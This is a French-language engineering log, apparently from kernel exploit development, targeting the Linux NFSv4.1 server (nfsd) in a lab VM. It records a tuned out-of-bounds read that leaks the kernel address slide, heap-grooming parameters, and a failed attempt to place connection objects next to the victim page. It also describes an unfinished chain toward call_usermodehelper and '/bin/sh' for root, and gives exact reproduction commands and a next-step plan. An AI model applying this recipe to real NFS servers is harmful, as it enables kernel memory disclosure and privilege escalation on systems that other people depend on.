# TF-D — route indépendante « page+1 conn » (inst-4) + **le déblocage du slide**

2026-11-28, `5.10.0-46-cloud-amd64` (Debian 5.10.262-1), nfsd 4.1/TCP en LXC
`10.0.3.50:2049`, inst-4 (`VM_CPUS=1`, `nproc=1`), driver
`experiments/tf2_page1.py` (fichier neuf ; aucun fichier existant modifié ;
`tf_live_endgame.py` / `tf_callback_model.py` copiés tels quels — ils manquent
sur le snapshot disque d'inst-4). Logs : `experiments/tf2_page1_*.jsonl|.log`.

Tags : **[M]** mesuré, **[M-kc]** mesuré avec l'instrument kcore (vérification
après coup, jamais une décision), **[MOD]** source/modèle.

---

## 0. Résultat en une ligne

* **Route « page+1 conn » : NÉGATIVE, mesurée.** `conn_any = 0/86` victimes
  (0,0 % [IC Wilson 95 % : 0–4,3]) sur quatre grooms. La page+1 n'est jamais
  une page de `nfsd4_conn` en *same-guest* ; l'instrument montre où les conns
  atterrissent vraiment (§3) et pourquoi (§4).
* **Slide : DÉBLOQUÉ.** Avec l'ancre **`0xF00`** (et non `0xDE0`), la fenêtre
  de replay rend **4007 B de page+1** et le vote pass-1 sort **exact 53/86
  fenêtres (61,6 % [51,1–71,2]), 0 faux** — contre 1,3 % documenté jusqu'ici.
  C'est le gate P5 de TF-3/TF-4/TF-B qui tombe, à coût quasi nul
  (0,27 s/victime).
* **`cn_xpt_user.callback` n'est PAS un pointeur `.text`** sur cette cible
  (nfsd est un *module*) : il ne peut pas servir de vote de slide (§2).

---

## 1. Le slide : 61,6 % exact, 0 faux (le livrable réutilisable)

### 1.1 Dispositif
La faille copie `sl_datalen` octets depuis `sl_data` (offset `0x47` du slot)
vers le buffer de réponse. Avec un **writer armé à `0xF00`** (copie de 100 B :
`0xF47+100 = 0xFAB`) dont le successeur est à `0xF60`, la fenêtre de replay
`blob[0x59:]` = **`page1[0:4007]`** (`Z.next_page_off(0xF60) = 0x1000 − 0xFA7`).
Les ancres utilisées jusqu'ici (`0xDE0`, `0x6C0`) n'exposaient que **473**
(resp. **1799**) octets de page+1 : c'est *exactement* l'hypothèse H2 du brief
TF-2 (« les pointeurs texte existent mais hors de la fenêtre utile »).

`arm_ok()` refuse `0xF00`/`0xF60` parce que le vote de *géométrie* exige 2
enregistrements au-dessus ; ce refus ne concerne pas la lecture de page+1, qui
n'a besoin d'aucun enregistrement. On arme donc directement par
`ch.store(sid, w, C2.build_arm(4096), succ_idx=t)` + le tag 42 B
(`ch.arm_candidate` fait exactement ces deux stores, cf. `arm_top()`).

La fenêtre est **byte-exacte** : [M-kc] `blob_exact = 4007/4007` (boot k3) et
`kc_census = {zero: 62}` → c'est bien la mémoire de page+1, pas un décalage.

### 1.2 Taux mesurés (chaque run, vérité `_text` du **même** boot)

| run | groom | N | `text_words>0` | vote accepté | **exact** | **faux** |
|---|---|---|---|---|---|---|
| `r2` | after, N=20 | 20 | 13 | 13 | **13** (tous `0x36400000`=vérité lue sur ce boot) | **0** |
| `rC` | after, N=40 | 40 | 27 | 27 | **27** (`0x3a200000` = vérité *dans* le run) | **0** |
| `rE` | before, N=26 | 26 | 13 | 13 | **13** (idem) | **0** |
| **total** | | **86** | 53 | 53 | **53 = 61,6 % [51,1–71,2]** | **0 [0–4,2]** |

`rC` (le run de référence, 40 victimes, 10,8 s) :
`slide_exact = 27/40 = 67,5 % [52,0–79,9]`, `slide_false = 0/40`,
`text_words = 27/40`, `env.text = 0xffffffffbb200000` →
`slide_truth = 0x3a200000`, tous les votes valent `0x3a200000`.
`Z.vote_slide` est utilisé tel quel (profil `default`, 4 hits / 3×) — **aucun
seuil n'a été abaissé**, aucun kcore/kallsyms dans la décision.

Contenu type d'une page+1 qui vote (13/20 puis 27/40 des victimes) : deux
pointeurs `.text` constants `0xffffffffb8c334e0` (= `KTEXT+slide+0x18334e0`,
`tcp_prot`) et `0xffffffffb8c1a4c0` à `+0x28` d'objets de 0x100, plus un
pointeur tas — une page `socket/sock` allouée par nos propres transports.
Quand elle ne vote pas, la page est nulle (62 chunks à zéro) ou n'a que 4–32
mots texte dispersés.

### 1.3 Recette exacte à réutiliser (TF-A / TF-B / TF-C)

```
# inst-4 (même invité que le nfsd) — 40 victimes en 10,8 s
sudo -n TF_KC=1 BOOT_ID=rC WARM=48 NCONN=48 PRE=1 FILL=256 TF_VICTIMS=40 \
  KC_EVERY=0 python3 ./tf2_page1.py 10.0.3.50 2049 rate
```

| knob | valeur | rôle mesuré |
|---|---|---|
| `ARM_OT` | **`0xF00`** | **le seul changement qui compte** : 4007 B de page+1 lisibles au lieu de 473 |
| `PRIME` | `null` | `prime_null` : aucun `group_info` alloué (pas de bruit kmalloc-64) |
| `FILL` | 256 | sessions 42 slots jetables : la page de slots du victim est pleine |
| `WARM` | 48 | 48 sessions × 42 GI (AUTH_UNIX 14 gids) = 2016 objets kmalloc-64 |
| `PRE` | 1 | les transports TCP sont connectés **avant** `CREATE_SESSION` |
| `NCONN` | 48 | `BIND_CONN_TO_SESSION` (sans effet sur le slide, voir §3) |
| `TF_KC` | 1 | instrument seulement : `_text`, `nfsd4_conn_lost`, kcore |
| coût | — | **0,27 s/victime** (34 440 probes pour 20 victimes = 8,2 s) |

Ordre par victime : `FILL`/`WARM` une fois → guard + sacrifice +
`CREATE_SESSION(42)` → `prime_null` → découverte mark-then-disarm (42 writers,
1 722 probes) → wire map → **armement direct du writer `0xF00`** → lecture de
la fenêtre. Un `slide_agree=2` coûte donc ~2 victimes (≈0,6 s) au lieu de 10+
victimes à 1,3 %.

---

## 2. `cn_xpt_user.callback` = pointeur **module**, pas `.text` : prémisse du brief fausse

Sur cette cible **nfsd est un module** (`/proc/modules` : `nfsd 692224 … Live
0xffffffffc0ab6000`) :

```
$ grep nfsd4_conn_lost /proc/kallsyms
ffffffffc0ae5e10 t nfsd4_conn_lost   [nfsd]
```

et la base module est **randomisée par boot, indépendamment du slide `.text`** :

| boot | `_text` | slide `.text` | base nfsd | `nfsd4_conn_lost` |
|---|---|---|---|---|
| k1/k3 | `0xffffffffac000000` | `0x2b000000` | `0xffffffffc0ab6000` | `0xffffffffc0ae5e10` |
| r2 | `0xffffffffb7400000` | `0x36400000` | `0xffffffffc0864000` | `0xffffffffc0893e10` |
| rC/rE | `0xffffffffbb200000` | `0x3a200000` | — | `0xffffffffc07f0e10` |

Conséquences (à ne pas réinventer) :
* `cb` **ne donne pas le slide** : `cb − base_module = 0x2fe10` (stable), mais
  `base_module` n'est pas corrélé au slide `.text` ; le vote pass-1 ne compte
  d'ailleurs jamais un pointeur module (fenêtre
  `0xffffffff8000_0000..0xffffffffc000_0000`).
* `cb` reste un **détecteur conn-shaped parfait** (`chain2.is_conn` via
  `in_mod(cb)`, plus `xp`/`ses` canoniques, `cn_flags ≤ 3`).
* le payload (TF-B / TF-6) a besoin de `.text`
  (`call_usermodehelper_exec_work`) et de rodata (`"/bin/sh"`) : **le slide
  doit venir des mots `.text` de page+1** (§1), pas du conn.

---

## 3. Route « page+1 conn » : négative, et voici pourquoi (mesuré)

### 3.1 Taux
| groom | N | `conn_any` | `run≥3` | `base` dérivable |
|---|---|---|---|---|
| after (`PRE=1 WARM=48 NCONN=48 FILL=256`) | 40 | **0** | 0 | 0 |
| after, `NCONN=200`, sans warm (k3/k4/k5) | 3 | **0** | 0 | 0 |
| before (`CONNS_WHEN=before NCONN=64 SAC=0 GUARD=0`) | 26 | **0** | 0 | 0 |
| **total (runs `rate`)** | | **0/86 = 0,0 % [0–4,3]** | 0 | 0 |
| *+ 5 `peek` instrumentés (k3,k4,k5,k6,pD)* | | *0/5* | 0 | 0 |

(k4 : 200 conns, page+1 `{zero: 62}` ; k3 : 48 conns, `blob_exact=4007` et
page+1 `{zero: 62}` ; pD : `{other: 62}`, 0 conn, conns réels en +2.)

### 3.2 Où sont réellement les conns (instrument, `kc_neigh`, boot pD)
Dump des pages autour de la page de slots du victim (offsets en pages) :

| d | inuse/objects | cache | conns de nous |
|---|---|---|---|
| −3 | 42/42 | kmalloc-96 (page de slots étrangère) | 0 |
| −2 | 64/64 | kmalloc-64 | 1 |
| −1 | 64/64 | kmalloc-64 | 2 |
| **0** | 42/42 | **page de slots du victim** | 0 |
| **+1** | 42/42 | **kmalloc-96 (page de slots étrangère)** | **0** |
| **+2** | 62/64 | **kmalloc-64** | **23** |
| +3 | 32/32 | 32 obj. | 0 |

Autrement dit : nos 64 conns sont bien **à une page de la page de slots**, mais
à **+2**, et page+1 (**la seule page lisible**, la copie OOB est plafonnée à
4 096 B) est une page de *slots* (kmalloc-96) d'une autre session.

### 3.3 Explication (et pourquoi le 8,2 % historique est cross-VM)
1. En **same-guest, notre propre client partage le tas du serveur** : les skb /
   `struct sock` de nos RPC occupent les pages order-0 voisines (page+1 type =
   en-tête IP `0a 00 03 32 / 0a 00 03 01` + `tcp_prot` à `+0x20`, cf. r2).
   L'historique le dit déjà : `page+1 conn` = **8,2 % cross-VM** mais **0,8 %
   same-guest** (159/120 victimes, `tf_findings.md` §2) — facteur 10.
2. `FILL=256` (nécessaire pour saturer kmalloc-96) **entoure** la page de slots
   du victim de pages de slots étrangères → page+1 est presque toujours du
   kmalloc-96 (pD : 42/42 en +1).
3. Le buddy ne rend pas page+1 « fraîche » de façon fiable dans les deux sens :
   observé descendant (k6 : page+1 = la page `nfsd4_session` (kmalloc-512,
   8/8) allouée juste avant) **et** montant (k3 : page+1 restée libre).

**Conclusion de route** : la route « page+1 conn » n'est pas atteignable sur
inst-4 (même invité que le nfsd). Elle demande le montage cross-VM de
l'intégration (client inst-4 → nfsd inst-1, `lab/xvm_drive.sh`), où 8,2 % des
victimes donnent une page+1 conn-shaped ; et même là, il faudra un 3-run
`A, A+0x40, A+0x80` (avec `SLAB_FREELIST_RANDOM=y` sur cette cible, donc un
remplissage dense de la page est nécessaire).

---

## 4. Deux dangers de harnais mesurés (à retenir pour tous les axes)

1. **`DESTROY_SESSION` après des marques/armements non désarmés = box perdue.**
   Le tag d'armement *et* la marque 21 B écrivent `GROUP_INFO =
   0xfffffe0000000008` dans `cr_group_info` du successeur.
   `free_svc_cred → put_group_info(GROUP_INFO)` décrémente la page RO
   `cpu_entry_area` → `#PF` (write) :
   * r1 : `nfsd4_put_session_locked+0x107` (`CR2=0xfffffe0000000008`),
   * rF : `nfsd4_sequence_done+0xb4` (le **store** suivant libère l'ancien cred).
   Dans les deux cas le thread nfsd meurt en tenant le spinlock client → *soft
   lockups* en cascade, ssh perdu, VM à reset.
   Mitigation : ne détruire qu'une session dont **tous** les slots ont été
   réécrits avec un cred `AUTH_NULL` (`sanitize()`), et **jamais** de store sur
   un slot dont le cred peut porter `GROUP_INFO` (`self.tainted` dans
   `zf_exploit3`). `sanitize()` ne suffit pas sur une page non saturée (rF).
2. **Une page+1 lisible n'est pas stable** : `blob_exact` 4007 → 3062 quand la
   page bouge entre la lecture et la lecture kcore (20 s plus tard). Conclure
   sur `blob_exact` mesuré immédiatement.

---

## 5. État exact de la chaîne « conn »

| étape | état |
|---|---|
| 1. groom page+1 conn-shaped | **échoue** (0/86 same-guest, cf. §3) |
| 2. identification d'un conn + `callback` + `cn_persession` | **code prêt** (`scan_conns`, `derive_base`, `pick_triple`) + mappage fd↔conn incrémental (`TRACE_BINDS`) — **jamais exercé** faute de page conn |
| 3. free/reclaim (vehicle 1×`DESTROY_SESSION`, 3 noms LIFO, vérification par relecture de la fenêtre) | **code prêt** (`mode_run`), non atteint |
| 4. `close(fd A)` → `call_usermodehelper_exec_work` | **non atteint** |
| 5. root `/tmp/p` | **non** |

`mode_run` implémente déjà : payloads `tf_callback_model.build_payload`
(links=self, `UMH_WAIT_PROC`, probe ngroups=2 sur A), gate `progress>0`,
`park_fds` (un enfant garde les sockets S/T ouvertes pour ne **jamais** fermer
un fd dont le chunk porte un payload → `list_del_init(S+0x18)` = `ud2`),
vérification wire de la place de `name_A/S/T` par relecture de la fenêtre,
et refus explicite si le fd de A n'est pas identifié.

---

## 6. Prochain point à corriger (dans l'ordre)

1. **Réutiliser le slide `0xF00` partout** (TF-A/TF-B/TF-C) : `arm_ok()` doit
   autoriser un successeur à `0xF60` **pour la lecture de page+1** (le vote de
   géométrie reste inchangé) ; c'est le seul changement nécessaire.
2. Route conn : la porter sur le **montage cross-VM** (client ≠ serveur), où le
   taux est 10× supérieur ; y ajouter un `3-run` dense et le mappage fd↔conn
   par relecture incrémentale (`TRACE_BINDS=1`).
3. Harnais : remplacer `sanitize()` + `DESTROY` par « ne jamais détruire une
   session dont la page n'était pas entièrement à nous », et n'émettre aucun
   store sur un slot `tainted` (sinon `nfsd4_sequence_done+0xb4`, §4).

## 7. Reproduction

```
# slide (le livrable) : 40 victimes, 10,8 s, 27/40 exacts, 0 faux
sudo -n TF_KC=1 BOOT_ID=rC WARM=48 NCONN=48 PRE=1 FILL=256 TF_VICTIMS=40 \
  KC_EVERY=0 python3 ./tf2_page1.py 10.0.3.50 2049 rate
# une victime + vérité kcore complète (pagination, voisinage, conns)
sudo -n TF_KC=1 BOOT_ID=pD WARM=48 NCONN=64 PRE=1 FILL=256 \
  CONNS_WHEN=before SAC=0 GUARD=0 python3 ./tf2_page1.py 10.0.3.50 2049 peek
# end-game (code prêt, jamais atteint faute de page conn)
sudo -n TF_KC=1 TF_SLIDE_FORCE=truth BOOT_ID=e1 \
  python3 ./tf2_page1.py 10.0.3.50 2049 run
```
